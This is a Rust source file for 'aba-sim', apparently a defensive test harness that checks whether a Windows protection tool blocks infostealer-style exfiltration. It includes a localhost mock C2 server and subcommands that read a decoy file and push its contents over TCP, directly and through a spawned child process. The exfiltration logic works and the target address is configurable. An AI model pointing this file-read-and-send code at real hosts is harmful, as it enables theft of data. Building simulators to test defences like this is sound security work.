use chrono::Utc;
use clap::{Parser, Subcommand};
use std::fs;
use std::io::{Read, Write};
use std::net::{TcpListener, TcpStream};
use std::path::PathBuf;
use std::process::Command;
use std::time::{Duration, Instant};

#[derive(Debug, Parser)]
#[command(
    name = "aba-sim",
    about = "Безопасный симулятор угроз для тестирования реакции ABA"
)]
struct Cli {
    #[command(subcommand)]
    command: Commands,
}

#[derive(Debug, Subcommand)]
enum Commands {
    /// Запустить локальный mock C2-сервер для фиксации, успели ли утечь байты.
    MockServer {
        #[arg(long, default_value = "127.0.0.1:48080")]
        bind: String,
    },
    /// Имитировать инфостилер: открыть приманку и попытаться отправить данные по TCP.
    Stealer {
        /// Путь к файлу-приманке.
        #[arg(long)]
        target: PathBuf,

        /// Адрес mock-сервера для имитации эксфильтрации.
        #[arg(long, default_value = "127.0.0.1:48080")]
        exfil: String,

        /// Искусственная пауза между чтением и отправкой (мс) для калибровки.
        #[arg(long, default_value_t = 0)]
        delay_ms: u64,

        /// Количество попыток отправки данных (чтобы проверить обрыв уже открытого и нового сокета).
        #[arg(long, default_value_t = 5)]
        rounds: u32,
    },
    /// Имитировать многопроцессный стилер: чтение приманки + запуск дочернего процесса-эксфильтратора.
    SpawnExfil {
        #[arg(long)]
        target: PathBuf,
        #[arg(long, default_value = "127.0.0.1:48080")]
        exfil: String,
    },
    /// Внутренняя подкоманда дочернего эксфильтратора.
    #[command(hide = true)]
    ChildExfil {
        #[arg(long)]
        exfil: String,
        #[arg(long)]
        bytes: usize,
    },
}

fn main() {
    let cli = Cli::parse();

    match cli.command {
        Commands::MockServer { bind } => run_mock_server(&bind),
        Commands::Stealer {
            target,
            exfil,
            delay_ms,
            rounds,
        } => run_stealer(&target, &exfil, delay_ms, rounds),
        Commands::SpawnExfil { target, exfil } => run_spawn_exfil(&target, &exfil),
        Commands::ChildExfil { exfil, bytes } => run_child_exfil(&exfil, bytes),
    }
}

fn run_mock_server(bind: &str) {
    let listener = TcpListener::bind(bind).expect("Не удалось запустить mock-сервер");
    println!(
        "[{}] Mock C2-сервер слушает {}. Ожидание подключений...",
        Utc::now().format("%H:%M:%S%.3f"),
        bind
    );

    for stream in listener.incoming() {
        match stream {
            Ok(mut s) => {
                let peer = s
                    .peer_addr()
                    .map(|a| a.to_string())
                    .unwrap_or_else(|_| "unknown".into());
                let _ = s.set_read_timeout(Some(Duration::from_secs(2)));
                let mut buf = Vec::new();
                let _ = s.read_to_end(&mut buf);
                println!(
                    "[{}] ВНИМАНИЕ: получено подключение от {} — утекло {} байт!",
                    Utc::now().format("%H:%M:%S%.3f"),
                    peer,
                    buf.len()
                );
            }
            Err(e) => eprintln!("Ошибка accept: {}", e),
        }
    }
}

fn run_stealer(target: &PathBuf, exfil: &str, delay_ms: u64, rounds: u32) {
    let pid = std::process::id();
    println!(
        "[aba-sim] PID={} | Старт имитации инфостилера. Цель: {}",
        pid,
        target.display()
    );

    // 1. Устанавливаем предварительный канал (имитация заранее открытого C2-сокета)
    let mut persistent_sock = TcpStream::connect(exfil).ok();
    if persistent_sock.is_some() {
        println!(
            "[aba-sim] Предварительный TCP-сокет до {} открыт (проверим сброс SetTcpEntry)",
            exfil
        );
    }

    let t0 = Instant::now();

    // 2. Читаем файл-приманку -> здесь ядро Windows генерирует Event 4663
    let data = match fs::read(target) {
        Ok(b) => b,
        Err(e) => {
            eprintln!("[aba-sim] Не удалось прочитать цель: {}", e);
            std::process::exit(1);
        }
    };
    println!(
        "[aba-sim] Прочитано {} байт за {:.2} мс",
        data.len(),
        t0.elapsed().as_secs_f64() * 1000.0
    );

    if delay_ms > 0 {
        std::thread::sleep(Duration::from_millis(delay_ms));
    }

    // 3. Пытаемся слить данные в заранее открытый сокет
    if let Some(ref mut s) = persistent_sock {
        match s.write_all(&data) {
            Ok(()) => println!(
                "[aba-sim] ПРЕДУПРЕЖДЕНИЕ: удалось записать {} байт в старый сокет (+{:.2} мс)",
                data.len(),
                t0.elapsed().as_secs_f64() * 1000.0
            ),
            Err(e) => println!(
                "[aba-sim] Старый TCP-сокет ОБОРВАН защитой (+{:.2} мс): {}",
                t0.elapsed().as_secs_f64() * 1000.0,
                e
            ),
        }
    }

    // 4. Пробуем открывать новые соединения в нескольких раундах
    for round in 1..=rounds {
        match TcpStream::connect_timeout(
            &exfil.parse().expect("Некорректный адрес exfil"),
            Duration::from_millis(800),
        ) {
            Ok(mut s) => match s.write_all(&data) {
                Ok(()) => println!(
                    "[aba-sim] Раунд {}/{}: удалось отправить {} байт (+{:.2} мс)",
                    round,
                    rounds,
                    data.len(),
                    t0.elapsed().as_secs_f64() * 1000.0
                ),
                Err(e) => println!(
                    "[aba-sim] Раунд {}/{}: ошибка записи (заблокировано): {}",
                    round, rounds, e
                ),
            },
            Err(e) => println!(
                "[aba-sim] Раунд {}/{}: соединение ЗАБЛОКИРОВАНО WFP (+{:.2} мс): {}",
                round,
                rounds,
                t0.elapsed().as_secs_f64() * 1000.0,
                e
            ),
        }
        std::thread::sleep(Duration::from_millis(250));
    }

    println!("[aba-sim] Симуляция завершена.");
}

fn run_spawn_exfil(target: &PathBuf, exfil: &str) {
    let pid = std::process::id();
    println!(
        "[aba-sim] PID={} | Многопроцессный тест. Чтение {}...",
        pid,
        target.display()
    );
    let data = fs::read(target).expect("Не удалось прочитать приманку");
    let exe = std::env::current_exe().expect("Не удалось определить путь к aba-sim");
    let mut child = Command::new(exe)
        .args([
            "child-exfil",
            "--exfil",
            exfil,
            "--bytes",
            &data.len().to_string(),
        ])
        .spawn()
        .expect("Не удалось запустить дочерний процесс");
    println!(
        "[aba-sim] Запущен дочерний эксфильтратор PID={}",
        child.id()
    );
    let _ = child.wait();
}

fn run_child_exfil(exfil: &str, bytes: usize) {
    std::thread::sleep(Duration::from_millis(100));
    let payload = vec![b'X'; bytes.min(4096)];
    match TcpStream::connect_timeout(
        &exfil.parse().expect("Некорректный адрес exfil"),
        Duration::from_millis(1000),
    ) {
        Ok(mut s) => {
            if s.write_all(&payload).is_ok() {
                println!("[aba-sim:child] Успел отправить {} байт", payload.len());
            }
        }
        Err(e) => println!("[aba-sim:child] Заблокирован: {}", e),
    }
}
